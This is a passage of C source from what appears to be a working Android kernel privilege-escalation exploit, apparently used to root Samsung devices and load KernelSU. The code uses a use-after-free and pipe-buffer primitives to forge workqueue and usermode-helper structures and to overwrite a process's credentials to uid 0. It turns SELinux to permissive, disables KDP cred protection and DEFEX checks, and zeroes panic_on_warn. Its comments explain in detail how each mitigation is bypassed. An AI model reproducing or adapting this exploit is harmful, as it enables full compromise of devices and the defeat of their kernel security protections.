                unsigned long long data = mark_va + ROOT_UMH_DATA_OFF;
                unsigned long long fake_pwq = mark_va + ROOT_UMH_PWQ_OFF;
                unsigned long long fake_wq = mark_va + ROOT_UMH_WQ_OFF;
                unsigned long long worklist = pool + POOL_WORKLIST_OFF;
                struct umh_kernel_data ud;
                unsigned long long *w;
                unsigned long long *p;
                unsigned char zero = 0;
                unsigned long long wl[2] = {entry, entry};
                int sn, wn;

                worklist_addr = worklist;
                entry_addr = entry;

                memset(&ud, 0, sizeof(ud));
                snprintf(ud.path, sizeof(ud.path), "%s", ROOT_UMH_PATH);
                snprintf(ud.arg, sizeof(ud.arg), "%s", "-c");
                if (snprintf(ud.command, sizeof(ud.command), "%s",
                             g_umh_ksu ? KSU_UMH_COMMAND :
                                         ROOT_UMH_COMMAND) >=
                    (int)sizeof(ud.command))
                    park_forever("umh command truncated");
                {
                    unsigned long long completion_addr =
                        data + __builtin_offsetof(struct umh_kernel_data,
                                                  completion);
                    unsigned long long path_addr =
                        data + __builtin_offsetof(struct umh_kernel_data,
                                                  path);
                    unsigned long long arg_addr =
                        data + __builtin_offsetof(struct umh_kernel_data,
                                                  arg);
                    unsigned long long command_addr =
                        data + __builtin_offsetof(struct umh_kernel_data,
                                                  command);
                    unsigned long long argv_addr =
                        data + __builtin_offsetof(struct umh_kernel_data,
                                                  argv);

                    ud.completion.next = completion_addr +
                        __builtin_offsetof(struct umh_completion, next);
                    ud.completion.prev = ud.completion.next;
                    ud.argv[0] = path_addr;
                    ud.argv[1] = arg_addr;
                    ud.argv[2] = command_addr;
                    ud.argv[3] = 0;
                    ud.envp[0] = 0;
                }
                memcpy((unsigned char *)mark + ROOT_UMH_DATA_OFF, &ud,
                       sizeof(ud));
                w = (unsigned long long *)((unsigned char *)mark +
                                           ROOT_UMH_WORK_OFF);
                memset(w, 0, sizeof(struct umh_subprocess_info));
                w[0] = fake_pwq | 0x15;
                w[1] = worklist;
                w[2] = worklist;
                w[3] = UMH_EXEC_WORK_STATIC + g_slide;
                w[4] = data + __builtin_offsetof(struct umh_kernel_data,
                                                 completion);
                w[5] = data + __builtin_offsetof(struct umh_kernel_data,
                                                 path);
                w[6] = data + __builtin_offsetof(struct umh_kernel_data,
                                                 argv);
                w[7] = data + __builtin_offsetof(struct umh_kernel_data,
                                                 envp);
                w[10] = UMH_NOFREE_CLEANUP_STATIC + g_slide;
                w[11] = 0; /* umh_keys_cleanup -> key_put(NULL) */
                p = (unsigned long long *)((unsigned char *)mark +
                                           ROOT_UMH_PWQ_OFF);
                memset(p, 0, 0x200);
                p[PWQ_POOL_OFF / 8] = pool;
                p[PWQ_WQ_OFF / 8] = fake_wq;
                /* On BZK6, an unbound wq causes the worker to update the
                 * real node_nr_active accounting. A private wq with flags
                 * zero keeps every post-work counter on this held page. */
                memset((unsigned char *)mark + ROOT_UMH_WQ_OFF, 0, 0x140);
                memcpy((unsigned char *)mark + ROOT_UMH_WQ_OFF + WQ_NAME_OFF,
                       "events_unbound", sizeof("events_unbound"));
                *(unsigned long long *)((unsigned char *)p + 0x68) =
                    fake_pwq + 0x68;
                *(unsigned long long *)((unsigned char *)p + 0x70) =
                    fake_pwq + 0x68;
                *(unsigned long long *)((unsigned char *)p + 0x78) =
                    fake_pwq + 0x78;
                *(unsigned long long *)((unsigned char *)p + 0x80) =
                    fake_pwq + 0x78;
                *(unsigned long long *)((unsigned char *)p + 0x88) =
                    fake_pwq + 0x88;
                *(unsigned long long *)((unsigned char *)p + 0x90) =
                    fake_pwq + 0x88;
                *(unsigned int *)((unsigned char *)p + 0x18) = 2;
                *(unsigned int *)((unsigned char *)p +
                                  PWQ_WORK_COLOR_OFF) = 1;
                *(unsigned int *)((unsigned char *)p +
                                  PWQ_NR_IN_FLIGHT_OFF + 4) = 1;
                *(unsigned int *)((unsigned char *)p +
                                  PWQ_NR_ACTIVE_OFF) = 1;
                if (!w[4] || w[1] != worklist || w[2] != worklist)
                    park_forever("umh fake work construction failed");
                {
                    unsigned long long selinux_alias =
                        image_static_alias(SELINUX_STATE_STATIC);

                    if (!selinux_alias ||
                        user_pipe_read_full(pf[0], (unsigned char *)mark,
                                            selinux_alias, &selinux_orig,
                                            1) != 1 ||
                        selinux_orig > 1)
                        park_forever("umh selinux pre-read failed");
                }
                sn = user_pipe_write(pf[1], (unsigned char *)mark,
                                     SELINUX_STATE_STATIC + g_slide,
                                     &zero, 1);
                logf("[+] umh selinux write n=%d\n", sn);
                if (sn != 1)
                    park_forever("umh selinux write failed");
                selinux_changed = 1;
                if (user_pipe_read_full(
                        pf[0], (unsigned char *)mark,
                        image_static_alias(SELINUX_STATE_STATIC),
                        &selinux_check, 1) != 1 ||
                    selinux_check != 0)
                {
                    (void)user_pipe_write(
                        pf[1], (unsigned char *)mark,
                        SELINUX_STATE_STATIC + g_slide,
                        &selinux_orig, 1);
                    park_forever("umh selinux readback failed");
                }
                wn = user_pipe_write(pf[1], (unsigned char *)mark,
                                     worklist, wl,
                                     sizeof(wl));
                logf("[+] umh user work=%#llx entry=%#llx data=%#llx "
                     "pwq=%#llx func=%#llx wl=%#llx write=%d\n",
                     work, entry, data, fake_pwq,
                     UMH_EXEC_WORK_STATIC + g_slide, worklist, wn);
                if (wn != (int)sizeof(wl))
                {
                    /* A short write may have changed only one link.  A
                     * producer may also have queued a real work item after
                     * our last snapshot.  Writing an empty head here can
                     * orphan that item and turn a recoverable failure into
                     * list_del corruption.  Do not guess at the live list;
                     * leave the experiment parked for a normal reboot. */
                    (void)user_pipe_write(
                        pf[1], (unsigned char *)mark,
                        SELINUX_STATE_STATIC + g_slide,
                        &selinux_orig, 1);
                    park_forever("umh partial worklist write");
                }
                {
                    unsigned long long check[2] = {0, 0};
                    int check_n = -1;
                    int observed = 0;

                    /*
                     * An idle worker can notice the directly linked item
                     * before this readback.  In that case the pool head and
                     * work entry are already self-linked; that is successful
                     * consumption, not a failed insertion.  Retry briefly
                     * across the linked -> consumed transition and accept
                     * either stable state.
                     */
                    for (int t = 0; t < 20; t++)
                    {
                        check_n = user_pipe_read_full(
                            pf[0], (unsigned char *)mark,
                            worklist, check, sizeof(check));
                        if (check_n == (int)sizeof(check) &&
                            check[0] == entry && check[1] == entry)
                        {
                            observed = 1;
                            logf("[+] umh worklist insertion verified\n");
                            break;
                        }
                        if (check_n == (int)sizeof(check) &&
                            check[0] == worklist &&
                            check[1] == worklist &&
                            w[1] == entry && w[2] == entry)
                        {
                            observed = 2;
                            logf("[+] umh work consumed before readback\n");
                            break;
                        }
                        usleep(1000);
                    }
                    if (!observed)
                    {
                        logf("[-] umh worklist readback n=%d "
                             "head=%#llx/%#llx entry=%#llx/%#llx\n",
                             check_n, check[0], check[1], w[1], w[2]);
                        /*
                         * Do not blindly rewrite the pool head here: an
                         * unexpected value may mean a worker or unrelated
                         * producer owns the list.  The held-zombie park and
                         * immediate device reboot are the safe cleanup.
                         */
                        park_forever("umh worklist readback failed");
                    }
                }
                work_inserted = 1;
            }
            if (!selinux_changed || !work_inserted)
                park_forever("umh critical state not committed");
            /* The UAF/worker handoff is complete. Stop the helper loops while
             * waiting for the loader so they cannot starve the watchdog. */
            atomic_store(&g_exec_tid, 1);
            atomic_store(&g_stop, 1);
            for (int fam = 40; fam < 48; fam++)
            {
                int s = socket(fam, SOCK_STREAM, 0);

                if (s >= 0)
                    close(s);
            }
            for (int proto = 0; proto < 4; proto++)
            {
                static const int protos[] = {132, 33, 136, 0};
                int s = socket(2, SOCK_STREAM, protos[proto]);

                if (s >= 0)
                    close(s);
            }
            {
                int ready = 0;
                int holder_unsafe = 0;
                unsigned long long orig = g_pipe_bufs;
                unsigned long long head[2] = {0, 0};
                unsigned char restored = 0xff;
                char queued = 0;
                int restored_pipe;
                int proof_waits = g_umh_ksu ? 900 : 300;

                for (int i = 0; i < proof_waits; i++)
                {
                    if (validate_root_proof() ||
                        (g_umh_ksu && verify_ksu_control() == 0))
                    {
                        if (!g_umh_ksu || verify_ksu_control() == 0)
                        {
                            ready = 1;
                            break;
                        }
                    }
                    if (g_umh_ksu && ksu_install_failed())
                    {
                        logf("[-] KernelSU loader reported failure; restoring "
                             "temporary kernel state\n");
                        break;
                    }
                    usleep(100000);
                }
                if (user_pipe_read_full(
                        pf[0], (unsigned char *)mark,
                        worklist_addr, head, sizeof(head)) !=
                        (int)sizeof(head) ||
                    head[0] != worklist_addr ||
                    head[1] != worklist_addr)
                {
                    logf("[-] umh worklist not safely consumed next=%#llx "
                         "prev=%#llx\n", head[0], head[1]);
                    park_forever("umh worklist remains linked");
                }
                {
                    unsigned long long *done_work =
                        (unsigned long long *)((unsigned char *)mark +
                                              ROOT_UMH_WORK_OFF);

                    if (done_work[1] != entry_addr ||
                        done_work[2] != entry_addr)
                        park_forever("umh fake work entry not self-linked");
                }
                if (user_pipe_write(
                        pf[1], (unsigned char *)mark,
                        SELINUX_STATE_STATIC + g_slide,
                        &selinux_orig, 1) != 1 ||
                    user_pipe_read_full(
                        pf[0], (unsigned char *)mark,
                        image_static_alias(SELINUX_STATE_STATIC),
                        &restored, 1) != 1 ||
                    restored != selinux_orig)
                    park_forever("umh selinux restore failed");
                selinux_changed = 0;
                /*
                 * Restore the original pipe-buffer array so a later
                 * process teardown frees a valid kmalloc object.
                 */
                restored_pipe = user_pipe_write(
                    pf[1], (unsigned char *)mark,
                    g_pipe_addr + PIPE_INFO_BUF_OFF,
                    &orig, sizeof(orig));
                if (restored_pipe != (int)sizeof(orig))
                    park_forever("umh pipe bufs restore failed");
                if (read(pf[0], &queued, 1) != 1 || queued != 'A')
                    park_forever("umh restored pipe validation failed");
                close(pf[0]);
                close(pf[1]);
                if (ready && g_umh_ksu &&
                    detach_held_zombies_from_adbd())
                {
                    holder_unsafe = 1;
                    ready = 0;
                }
                if (ready && validate_root_proof())
                    logf(g_umh_ksu ? "KERNELSU_PROOF_VALIDATED\n" :
                                     "ROOT_PROOF_VALIDATED\n");
                else if (ready && g_umh_ksu && verify_ksu_control() == 0)
                    logf("KERNELSU_CONTROL_VALIDATED\n");
                else if (holder_unsafe)
                    logf("KERNELSU_HOLDER_UNSAFE\n");
                else
                    logf(g_umh_ksu ? "KERNELSU_MISSING\n" :
                                     "UMHPIPE_MISSING\n");
                if (g_held)
                    park_forever("umhpipe done; failed-plant zombies held");
                return ready ? 0 : 1;
            }
        }
        else if (pipewrite_mode)
        {
            g_pipe_write = 1;
            logf("[+] pipewrite: target is the traced anon page\n");
        }
        else if (readaddr_mode)
        {
            unsigned long long phys = g_read_addr - LINEAR_MAP_BASE;
            unsigned long long pfn = phys >> 12;

            g_pipe_target_page = VMEMMAP_BASE +
                (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
            g_pipe_target_off = (unsigned int)(phys & 0xfffULL);
            logf("[+] readaddr addr=%#llx phys=%#llx pfn=%#llx "
                 "spage=%#llx off=%#x\n", g_read_addr, phys, pfn,
                 g_pipe_target_page, g_pipe_target_off);
        }
        else if (readwq_mode)
        {
            g_pipe_target_page = 0;
            g_pipe_target_off = 0;
            logf("[+] readwq: static system_unbound_wq target\n");
        }
        else
        {
            logf("[+] pipe user-marker test: target is the traced anon page\n");
        }
        if (stage_write(0, 0, "selinux", raw, NULL,
                        SELINUX_STATE_STATIC))
            park_forever("selinux write failed");
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] piperead plant attempt %d/3\n", a + 1);
            run_plant(g_pipe_addr + PIPE_INFO_BUF_OFF, 1, 6, &r, raw, 0);
        }
        if (!r.ok)
            park_forever("piperead plant failed");
        if (umhpipe_mode)
        {
            unsigned long long mark_va =
                LINEAR_MAP_BASE + (marker_pfn << 12);
            unsigned long long entry =
                mark_va + ROOT_UMH_WORK_OFF + WORK_ENTRY_OFF;
            unsigned long long wl[2] = {entry, entry};
            int ready = 0;

            errno = 0;
            rn = write(pf[1], wl, sizeof(wl));
            rerr = errno;
            logf("[+] UMHWRITE wl=%#llx entry=%#llx n=%zd errno=%d\n",
                 g_umh_pool + POOL_WORKLIST_OFF, entry, rn, rerr);
            for (int fam = 40; fam < 48; fam++)
            {
                int s = socket(fam, SOCK_STREAM, 0);

                if (s >= 0)
                    close(s);
            }
            for (int proto = 0; proto < 4; proto++)
            {
                static const int protos[] = {132, 33, 136, 0};
                int s = socket(2, SOCK_STREAM, protos[proto]);

                if (s >= 0)
                    close(s);
            }
            for (int i = 0; i < 100; i++)
            {
                if (access(ROOT_PROOF_PATH, F_OK) == 0)
                {
                    ready = 1;
                    break;
                }
                usleep(100000);
            }
            logf(ready ? "UMHPIPE_STARTED\n" : "UMHPIPE_MISSING\n");
            logf("[+] umhpipe done; parking to hold work page\n");
            for (;;)
                sleep(3600);
        }
        if (pipewrite_mode)
        {
            unsigned long long w = 0xaabbccddeeff0011ULL;

            errno = 0;
            rn = write(pf[1], &w, sizeof(w));
            rerr = errno;
            logf("[+] PIPEWRITE wn=%zd errno=%d marker=%#llx want=%#llx\n",
                 rn, rerr, mark != MAP_FAILED ? mark[0] : 0,
                 0xaabbccddeeff0011ULL);
            logf(mark != MAP_FAILED && mark[0] == 0xaabbccddeeff0011ULL
                     ? "PIPEWRITE_OK\n" : "PIPEWRITE_BAD\n");
            logf("[+] pipewrite done; parking\n");
            for (;;)
                sleep(3600);
        }
        if (readaddr_mode)
        {
            unsigned char buf[0x400];
            size_t want = 0x1000 - g_pipe_target_off;
            size_t got;

            if (want > sizeof(buf))
                want = sizeof(buf);
            memset(buf, 0, sizeof(buf));
            errno = 0;
            rn = read(pf[0], buf, want);
            rerr = errno;
            if (rn < 0 && rerr == EINTR)
            {
                errno = 0;
                rn = read(pf[0], buf, want);
                rerr = errno;
            }
            got = rn > 0 ? (size_t)rn : 0;
            logf("[+] READADDR addr=%#llx n=%zd errno=%d\n",
                 g_read_addr, rn, rerr);
            for (size_t i = 0; i < got; i += 16)
            {
                char line[96];
                int pos = snprintf(line, sizeof(line), "%04zx:", i);

                for (size_t j = 0; j < 16 && i + j < got; j++)
                    pos += snprintf(line + pos, sizeof(line) - (size_t)pos,
                                    " %02x", buf[i + j]);
                logf("RD %s\n", line);
            }
            logf("[+] readaddr done; parking\n");
            for (;;)
                sleep(3600);
        }
        errno = 0;
        rn = read(pf[0], &val, sizeof(val));
        rerr = errno;
        logf("[+] PIPEREAD rn=%zd errno=%d val=%#llx want=%#llx\n", rn,
             rerr, val, 0x1122334455667788ULL);
        if (rn < 0 && rerr == EINTR)
        {
            errno = 0;
            rn = read(pf[0], &val, sizeof(val));
            rerr = errno;
            logf("[+] PIPEREAD retry rn=%zd errno=%d val=%#llx\n", rn,
                 rerr, val);
        }
        logf(rn == 8 && val == 0x1122334455667788ULL
                 ? "PIPEREAD_OK\n" : "PIPEREAD_BAD\n");
        if (readwq_mode)
            logf("READWQ val=%#llx rn=%zd errno=%d\n", val, rn, rerr);
        logf("[+] piperead done; parking\n");
        for (;;)
            sleep(3600);
    }
    else if (ksu_mode)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));

        /*
         * Same real-cred chain as the verified timer shell, plus the DEFEX
         * hash clear and a handoff to the KSU late-load worker.  The cred
         * stays a KDP-tracked object, so no KDP cred-protection panic.
         */
        if (stage_write(0, 0, "selinux", raw, NULL,
                        SELINUX_STATE_STATIC))
            park_forever("selinux write failed");
        logf("[+] selinux_state.enforcing cleared (permissive)\n");
        if (stage_write(0, 0, "defex_hash", raw, NULL,
                        CREDS_FAST_HASH_STATIC +
                            (unsigned long long)C * 8))
            park_forever("defex hash clear failed");
        logf("[+] DEFEX creds_hash[%d] cleared\n", C);
        if (stage_write(R + CRED_SECUREBITS_OFF, 0, "securebits",
                        raw, NULL, 0))
            park_forever("securebits write failed");
        logf("[+] real cred securebits cleared\n");
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] uid plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw, 0);
        }
        if (!r.ok)
            park_forever("no successful uid plant");
        logf("[+] real cred uid=0 landed; waking child\n");
    }
    else if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        /*
         * timer shell: also make SELinux permissive for the shell.  A
         * shell-domain root cannot write /sys/fs/selinux/enforce (policy
         * denies it), so clear selinux_state.enforcing with one zero
         * plant before waking the child.
         */
        if (shell_mode)
        {
            if (stage_write(0, 0, "selinux", raw, NULL,
                            SELINUX_STATE_STATIC))
                park_forever("selinux write failed");
            logf("[+] selinux_state.enforcing cleared (permissive until "
                 "reboot)\n");
            /*
             * Android sets SECURE_NOROOT in securebits; with it set the
             * euid=0 exec never re-grants the bset, so the shell has no
             * CAP_SETGID and cannot add the /data groups.  Clear
             * securebits on the child's real cred.
             */
            if (stage_write(R + CRED_SECUREBITS_OFF, 0, "securebits",
                            raw, NULL, 0))
                park_forever("securebits write failed");
            logf("[+] real cred securebits cleared (SECURE_NOROOT off)\n");
        }
        /*
         * Diagnostic: zero-plant selinux_state.enforcing (offset 0) first.
         * getenforce then reveals whether the rb_erase write lands at all.
         */
        if (stage_write(0, 0, "selinux", raw, NULL, SELINUX_STATE_STATIC))
            logf("[-] selinux plant failed (write did not fire)\n");
        else
            logf("[+] selinux plant done; check getenforce\n");
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw, 0);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else if (g_umh_stage)
    {
        struct plant_res r;
        unsigned long long worklist = UMH_POOL_ADDR + POOL_WORKLIST_OFF;
        int ready = 0;

        memset(&r, 0, sizeof(r));
        if (!g_slide_set &&
            stage_write(0, 0, "selinux", raw, NULL,
                        SELINUX_STATE_STATIC))
            park_forever("selinux write failed");
        logf("[+] umh worklist=%#llx wq=%#llx pool=%#llx\n",
             worklist, UMH_WQ_ADDR, UMH_POOL_ADDR);
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] umh plant attempt %d/3\n", a + 1);
            run_plant(worklist, 1, 3, &r, raw, 0);
        }
        if (!r.ok)
            park_forever("umh plant failed");
        /*
         * Wake the system_unbound_wq pool without a call primitive: an
         * unknown net family makes the kernel call request_module(), which
         * queues a real UMH work on the same dfl_pwq and wakes its worker.
         * Our fake work is already linked on that pool's worklist, so the
         * worker executes it too.
         */
        for (int fam = 40; fam < 48; fam++)
        {
            int s = socket(fam, SOCK_STREAM, 0);

            if (s >= 0)
                close(s);
        }
        for (int i = 0; i < 100; i++)
        {
            if (access("/data/local/tmp/temp_su.sock", F_OK) == 0)
            {
                ready = 1;
                break;
            }
            usleep(100000);
        }
        logf(ready ? "UMH_ROOTD_READY\n" : "UMH_ROOTD_MISSING\n");
        logf("[+] umh stage done; parking to hold fake work page\n");
        for (;;)
            sleep(3600);
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        /*
         * The fake erase has to use the self-parent node (RB_EMPTY_NODE)
         * so that rb_next() returns NULL and the posix-cpu-timers exit
         * loop stops.  That takes timerqueue_del()'s WARN_ON_ONCE.  Zero
         * panic_on_warn first with a plain zero plant so the WARN cannot
         * turn into a reboot.
         */
        if (stage_write(0, 0, "panic_on_warn", raw, NULL,
                        PANIC_ON_WARN_STATIC))
            park_forever("panic_on_warn pre-plant failed");
        /*
         * KDP cred protection: the child's task->cred is about to point at
         * a page KDP never registered, which panics the kernel with
         * "KDP CRED PROTECTION VIOLATION" on the first context switch.
         * kdp_enable == 0 turns security_integrity_current() into a no-op
         * and makes kdp_get_usecount()/inc/dec fall back to cred->usage.
         *
         * The image mapping of kdp_enable is KDP-protected (the direct
         * write panicked), so write the linear-map alias of the same
         * physical page instead.  g_base is the direct-map base detected
         * by calibrate_base(); KASLR does not move the physical image.
         */
        {
            unsigned long long kdp_alias =
                g_base + g_phys_load +
                (KDP_ENABLE_STATIC - KERNEL_VA_BASE);

            logf("[+] kdp_enable alias=%#llx (g_base=%#llx)\n",
                 kdp_alias, g_base);
            if (stage_write(kdp_alias, 0, "kdp_enable_alias", raw, NULL, 0))
                park_forever("kdp_enable alias zero failed");
        }
        logf("[+] kdp_enable disabled (KDP cred protection off)\n");
        /*
         * Clear the child's DEFEX stored-credential slot before the wake:
         * task_defex_check_creds() reads creds_hash[child_pid] and compares
         * the stored uid against the forged one; a zero entry matches uid 0
         * and the check passes ("mov w0, wzr; ret" path).
         */
        if (stage_write(0, 0, "defex_hash", raw, NULL,
                        CREDS_FAST_HASH_STATIC +
                            (unsigned long long)C * 8))
            park_forever("defex hash clear failed");
        logf("[+] DEFEX creds_hash[%d] cleared\n", C);
        /*
         * Point task->cred at the reclaimed node.  parent_color == node
         * makes rb_erase write the node address into task->cred; the
         * erase dirties uid (parent color high half), gid/suid
         * (__rb_change_child target) and sgid/euid (rb_left target).
         * The two zero plants below repair uid/gid and euid/egid.
         */
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc, 0))
            park_forever("fake cred write failed");
        /* From here the child's task->cred points into the fake pool page. */
        g_cred_live = 1;
        /* A genuine slide of 0 is valid (64KB-granular KASLR can draw 0);
         * only park when no plant ever computed a slide. */
        if (!g_slide_set)
            park_forever("no KASLR slide");
        logf("[+] fake cred=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        /*
         * The zero plant writes 8 bytes at once.  selinux_state is
         * { enforcing(0), checkreqprot(1), initialized(2), policycap[](3..) }
         * (verified in our vmlinux: security_sid_to_context_core reads the
         * byte at +2 with TBNZ bit 0).  Writing at +0 would clear
         * "initialized" too, and the kernel then treats every SID as
         * "before initial load_policy": getpeercon() fails with EINVAL, all
         * property sets get PROP_ERROR_PERMISSION_DENIED, system_server
         * dies on its next property set and the softdog eventually panics
         * the phone -- exactly the crash loop of the first three app runs.
         *
         * Instead aim the 8-byte zero at selinux_state-7 (same as the shell
         * mode): the window covers the tail bytes of the idle
         * avc_latest_notif_update.notif_lock at -8 (4-byte qspinlock +
         * padding -- zeroing is a no-op while uncontended), plus padding,
         * plus enforcing itself.  initialized stays 1.
         */
        if (stage_write(SELINUX_STATE_STATIC + g_slide, 0,
                        "selinux", raw, NULL, 0))
            park_forever("selinux write failed");
        if (read_panic_on_warn() != 0 &&
            stage_write(PANIC_ON_WARN_STATIC, 0,
                        "panic_on_warn", raw, NULL, 0))
            park_forever("panic_on_warn write failed");
        /*
         * DIAGNOSTIC: keep uid 2000 instead of 0.  If the child survives
         * the wake now, the killer targets uid==0 specifically (DEFEX/KDP
         * credential check); if it still dies, the cause is elsewhere
         * (page lifetime / refcount / context).
         */
        if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL, 0))
            park_forever("fake uid fix failed");
        if (stage_write(fc.A + 0x14, 0, "fake_euid", raw, NULL, 0))
            park_forever("fake euid fix failed");
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    /* The child is gone; nothing references the fake cred page anymore. */
    g_cred_live = 0;
    if (ksu_mode)
    {
        if (verify_ksu_control() == 0)
            logf("KSU_LOADED\n");
        else
            logf("KSU_MISSING\n");
        drain_spray(0);
        logf("[+] ksu pool drained; KSU holds root now\n");
        if (g_held)
        {
            logf("[!] %d failed-plant zombie(s) held; this process stays "
                 "alive as the holder\n", g_held);
            logf("PARKED_AFTER_SUCCESS\n");
            park_forever("ksu stage done; zombie holder until reboot");
        }
        logf("[+] done (reboot reverts to stock; rerun to re-root)\n");
        return 0;
    }
    if (g_fake_stage)
    {
        /*
         * Authoritative success check (RootMyGalaxy verify_kernelsu_control)
         * replaces the script-side /proc/modules grep: the module can be
         * listed yet broken, and only the driver ioctl proves the control
         * path works.  The app greps stdout for KSU_LOADED.
         */
        if (verify_ksu_control() == 0)
            logf("KSU_LOADED\n");
        else
            logf("KSU_MISSING\n");
        /*
         * KSU is loaded by now and su(0) goes through the KSU path, so the
         * fake cred page is no longer required.  Drain the fake pool to
         * release the ~2GB of queued skb data -- a holder parking on that
         * starves kernel threads and the softdog panics ~100s later
         * (verified twice in kmsg).
         *
         * Exiting is only safe when no failed-plant zombies are held.
         * This process's death reparents them to init, which reaps them,
         * and release_task() then runs cleanup_timerqueue() on their
         * stale nodes -- nodes that live in pages the drain just freed
         * and the allocator handed to whoever came next.  That UAF write
         * corrupted arbitrary kernel data on the first app run (mass app
         * kills, damaged on-disk app file metadata, panic).  With
         * zombies held, park instead: the pools are drained by then, so
         * parking is cheap and the phone stays responsive.
         */
        drain_spray(1);
        logf("[+] fake pool drained; KSU holds root now\n");
        if (g_held)
        {
            logf("[!] %d failed-plant zombie(s) held; this process stays "
                 "alive as the holder\n",
                 g_held);
            logf("PARKED_AFTER_SUCCESS\n");
            park_forever("fake stage done; zombie holder until reboot");
        }
        logf("[+] done (reboot reverts to stock; rerun to re-root)\n");
        return 0;
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
